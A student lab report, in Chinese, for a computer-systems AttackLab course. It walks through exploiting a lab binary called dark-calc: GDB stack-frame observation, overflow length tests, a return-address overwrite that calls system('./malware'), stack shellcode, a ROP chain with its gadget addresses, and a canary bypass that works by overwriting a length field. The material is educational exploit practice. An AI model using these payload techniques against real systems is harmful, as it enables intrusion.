# ICS Lab 3 AttackLab 实验报告

## 一、观察 input 栈帧（20 分 · 报告）

### 1.1 实验目标

<!-- 用自己的话描述本任务要观察什么、验证什么 -->

观察input函数的栈帧，解析调用方，分析调用栈帧的建立。

### 1.2 调试方法与过程

<!-- 写明使用的命令、断点位置、观察的寄存器/内存、操作步骤等 -->

```bash
file attack/dark-calc
b input
r                     #利用GEF提取信息并显示
```





### 1.3 分析结论

<!-- 结合 gets、strcpy 等调用说明栈帧布局带来的问题 -->

1.观察trace部分得知input由main调用。</br>
2.观察code:x86:64部分的汇编，input前三条指令是在将调用前栈帧（rbp）保存，然后减去0x10得到当前栈帧。</br>
3、4.rbp+0x8处是0x0000000000401ad1,是main的一条mov指令，将eax置0，这条指令位于input的调用之后，CPU在调用前将这一指令压入栈。</br>
5.leave将rsp移到rbp并+8，然后pop rbp。ret则是pop rip。call则是将下一条指令压栈然后跳转。序言将调用者的rbp压栈，然后建立当前调用的栈帧，并为临时变量分配空间。

### 1.4 实验截图

![](img/before_leave.png "leave执行前")
![](img/before_ret.png "leave执行后，ret执行前")
![](img/after_ret.png "ret执行后")

---

## 二、不同长度字符串测试 dark-calc（5 分 · 报告）

### 2.1 测试方法

<!-- 说明输入如何构造、运行方式、如何判断正常/崩溃 -->

```bash
b *0x40199f #gets调用之后的一条指令
run
c
```

分别输入不同长度的'A'构成的字符串，观察各寄存器，以'AAAA'的内存布局为标准观察。

### 2.2 测试结果记录

<!-- 可按需增删行 -->

| 序号 | 输入长度 | 输入内容 | 程序输出 |  现象 / 是否崩溃 |
| --- | --- | --- | --- | --- |
| 1 | 4 | 'A'*4 | 正常echo | 继续循环 |
| 2 | 20 | 'A'*20 | echo的字符串实际为'A'*15 | 继续循环 |
| 3 | 32 | 'A'*32 | 未成功输出 | Program terminated with signal SIGSEGV, Segmentation fault. |
| 4 | 24 | 'A'*24 | 未成功输出 | Program terminated with signal SIGBUS, Bus error. |
| 5 | 0 | \0 | 42_is_The_Ànswer | 正常退出 |

### 2.3 结果分析

<!-- 解释不同长度区间分别覆盖了哪些栈数据，以及为什么会出现对应现象 -->

输入20*'A'后，rbp被部分覆盖，而返回地址rbp+8正常，因此可以“正常”echo（但是多余的字符会被截断）；</br>
输入24*'A'后，rbp与rbp+8都被覆盖，且rbp+8存放的地址看上去是一条合法的指令，但是不能正常运行完整个程序，因为中间指令是不符合预期的；</br>
输入32*'A'后，不但rbp与rbp+8都被覆盖，且rbp+8明显是一个字符串而不是一个可跳转的命令，发生段错误。

### 2.4 实验截图

![](img/4'A's.png "输入4*'A'后的内存")
![](img/20'A's.png "输入20*'A'后的内存")
![](img/24'A's.png "输入24*'A'后的内存")
![](img/32'A's.png "输入32*'A'后的内存")

---

## 三、利用缓冲区漏洞执行 ./malware（25 分 · 测试 + 5 分 · 报告）

### 3.1 漏洞分析

<!-- 说明漏洞位置、可利用的输入、程序中的相关代码 -->

注意到输入时的提示为15个字符，加上'\0'应该总共是16个字符的长度，故输入大于等于16个字符即可溢出缓冲区。

### 3.2 利用思路

<!-- 用自己的话描述从输入到执行 ./malware 的完整控制流 -->

构造溢出字符串："./malware\0"+ 填充字节（至16） + p64(0x401a6b)(跳到一条设置edi值的mov指令，使随后调用system("./malware")) + '\n'。

### 3.3 关键地址与偏移

| 项目 | 地址 / 偏移 | 说明 |
| --- | --- | --- |
| 输入缓冲区起始位置 | rbp - 0x10 |  |
| saved rbp 偏移 | rbp |  |
| return address 偏移 | rbp + 0x8 |  |
| 使用的函数 / gadget 地址 | 0x401a6b | mov指令传递下一条指令的参数 |



### 3.4 运行结果

![](img/payload%20result.png)

---

## 四、用 GDB 检查 main 函数机器码（5 分 · 报告）

### 4.1 使用的 GDB 命令

```bash
b *main
b *0x401adb
run
c
```

### 4.2 main 函数机器码及对应汇编指令

```asm
0x0000000000401ac3 <+0>:     55                      push   rbp
0x0000000000401ac4 <+1>:     48 89 e5                mov    rbp,rsp    #与上一行一起组成序言
0x0000000000401ac7 <+4>:     b8 00 00 00 00          mov    eax,0x0    #准备调用
0x0000000000401acc <+9>:     e8 a6 fe ff ff          call   0x401977 <input>    #调用input
0x0000000000401ad1 <+14>:    b8 00 00 00 00          mov    eax,0x0    #准备调用eval
0x0000000000401ad6 <+19>:    e8 fc fe ff ff          call   0x4019d7 <eval>    #调用eval
0x0000000000401adb <+24>:    eb ea                   jmp    0x401ac7 <main+4>    #循环
```

### 4.3 机器码在内存中的存储方式

#### 4.3.1 操作步骤

在 `input` 入口处下断点并执行到那里：

```gdb
b *input
run
```

用 `disas` 列出 `main` 的汇编和机器码：

```gdb
disas /r main
```

由输出可知，`main` 第一条指令的起始地址是 `0x401ac3`。使用 `x` 检查该地址附近、向高地址方向的内存：

```gdb
x/24bx 0x401ac3
```

输出示例：

```text
0x401ac3 <main>:        0x55    0x48    0x89    0xe5    0xb8    0x00    0x00    0x00
0x401acb <main+8>:      0x00    0xe8    0xa6    0xfe    0xff    0xff    0xb8    0x00
0x401ad3 <main+16>:     0x00    0x00    0x00    0xe8    0xfc    0xfe    0xff    0xff
```


然后在 `main` 第一条指令处下断点，逐条执行并观察 `rip`：

```gdb
b *main
run
info registers rip
si
info registers rip
si
info registers rip
si
info registers rip
```

#### 4.3.2 前三行汇编对应的机器码

| 汇编指令 | 机器码 | 内存区间 | 指令长度 |
| --- | --- | --- | --- |
| `push rbp` | `55` | `0x401ac3` – `0x401ac3` | 1 字节 |
| `mov rbp,rsp` | `48 89 e5` | `0x401ac4` – `0x401ac6` | 3 字节 |
| `mov eax,0x0` | `b8 00 00 00 00` | `0x401ac7` – `0x401acb` | 5 字节 |

下一条指令 `call input` 从 `0x401acc` 开始。

#### 4.3.3 内存中的排列方式

机器码按地址从小到大的顺序连续存放，指令之间没有额外填充字节。

```text
低地址                                                              高地址
+--------+--------+--------+--------+--------+--------+--------+--------+--------+
| 0x55   | 0x48   | 0x89   | 0xe5   | 0xb8   | 0x00   | 0x00   | 0x00   | 0x00   |
+--------+--------+--------+--------+--------+--------+--------+--------+--------+
0x401ac3 0x401ac4 0x401ac5 0x401ac6 0x401ac7 0x401ac8 0x401ac9 0x401aca 0x401acb
|-- push rbp --|
         |------ mov rbp,rsp ------|
                                      |---------- mov eax,0x0 ----------|
```

对于多字节立即数或偏移，x86-64 使用小端序存储，即低字节放在低地址。例如后面的：

```asm
0x401acc: e8 a6 fe ff ff   call 0x401977 <input>
```

其中 4 字节相对偏移是 `0xfffffea6`，内存中按 `a6 fe ff ff` 存放。

### 4.4 分析结论

main包括了序言，以及一个无限循环的input与eval调用。

从机器码在内存中的排列可以看出：机器码按地址递增顺序连续存放，指令之间没有填充。逐条执行时 `rip` 依次变为 `0x401ac4`、`0x401ac7`、`0x401acc`，与每条指令的字节长度一致。

---

## 五、栈空间执行（25 分 · 测试 + 5 分 · 报告）

### 5.1 栈空间机制观察

<!-- 说明程序如何设置栈、栈的可执行权限、固定地址等信息 -->

观察符号表得到T init_fixed_stack、B fixed_stack_top，推测程序设置了固定栈顶以及初始化固定栈。反汇编init_fixed_stack得到它在0x721000000000 映射了一块 RWX 内存，前后带guard_page，中间长48字节。

### 5.2 关键地址与栈布局

| 项目 | 地址 / 偏移 | 
| --- | --- | 
| 栈映射基址 | 0x721000000000 | 
| 栈顶 | 0x721000801000 | 
| 输入缓冲区地址 | 0x721000800fd0 | 
| 缓冲区到 guard page 的距离 | 0x30 | 
| 返回地址偏移 | 距 buffer 24 | 

### 5.3 shellcode 设计

<!-- 说明 shellcode 的功能、字节含义、长度限制 -->

```asm
mov edi, 4              ; bf 04 00 00 00
mov eax, 0x401a87       ; b8 87 1a 40 00
call rax                ; ff d0
jmp $                   ; eb fe
```
目标是调用0x401a87处的grade_eval，传入参数4.

### 5.4 payload 结构

```text
shellcode(16) + saved rbp(8) + p64(0x721000800fd0) + '\n'
```

### 5.5 运行结果

![](img/run%20on%20stack.png)

---

## 六、ROP（10 分 · 测试 + 10 分 · 报告）

### 6.1 gadget 表

<!-- 记录 gadget 的查找方法和结果 -->

| gadget | 地址 | 用途 |
| --- | --- | --- |
| pop rdi; ret | 0x401a33 | 给 grade_eval 设置第一个参数 rdi = 4 |
| ret | 0x401a34 | 调整栈对齐，避免 printf 因 movaps 崩溃 |


### 6.2 ROP 链设计

```text
padding(24)
ret                 ; 
pop rdi; ret
4
grade_eval
ret                 ; 
pop rdi; ret
0
exit@plt
```

### 6.3 运行结果

![](img/run%20rop.png)


---

## 七、Canary（10 分 · 测试 + 10 分 · 报告）

### 7.1 结构体与栈布局

| 项目 | 相对位置 / 偏移 |
| --- | --- |
| expression | rbp-0x120 / 0 |
| logMsg | rbp-0xa0 / 0x80 |
| len | rbp-0x20 / 0x100 |
| pad | rbp-0x18 / 0x108 |
| canary | rbp-0x8 / 0x118 |
| saved rbp | rbp / 0x120 |
| return address | rbp+0x8 / 0x128 |

### 7.2 漏洞点分析

<!-- 说明 gets、memcpy 与结构体字段重叠带来的问题 -->

调用了gets（无长度校验）,使memcpy参数中用到的len可被覆盖。

### 7.3 绕过 Canary 的思路

<!-- 说明如何在不破坏 canary 的情况下改写返回地址 -->

mem第一个参数是f.logMsg + f.len，令len=0xa8即可使其成为返回地址，且注意输入长度不要超过0x118以免破坏canary。

### 7.4 运行结果

![](img/run%20canary.png)
